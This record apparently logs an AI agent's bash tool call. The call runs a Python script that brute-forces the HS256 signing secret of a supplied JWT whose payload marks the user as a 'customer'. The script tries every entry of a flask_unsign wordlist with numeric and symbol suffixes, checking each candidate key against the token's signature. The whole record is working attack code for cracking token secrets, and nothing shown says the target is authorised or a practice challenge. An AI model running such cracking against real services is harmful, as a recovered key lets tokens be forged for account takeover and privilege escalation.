# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"pip list 2\u003e/dev/null | grep -i -E 'jwt|jose'; python3 -c \"import jwt; print(jwt.__version__)\" 2\u003e/dev/null; python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\nwl='/home/djx/.local/lib/python3.10/site-packages/flask_unsign_wordlist/wordlists/all.txt'\nmods = ['', '1','123','2024','2025','!','@','#','$','12','1234','23','789','111','000','007','666','888','999','101','202','303','12345','54321','123456','654321','1234567','12345678','123456789','1234567890']\nn=0\nfound=None\nfor line in open(wl,'rb'):\n    w=line.rstrip(b'\\n').rstrip(b'\\r')\n    for m in mods:\n        k=w+m.encode()\n        n+=1\n        if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=k; break\n    if found: break\nprint('attempts',n,'found',found)\nEOF","timeout":600},"identifier":"jwt_key_numeric_brute"}
```

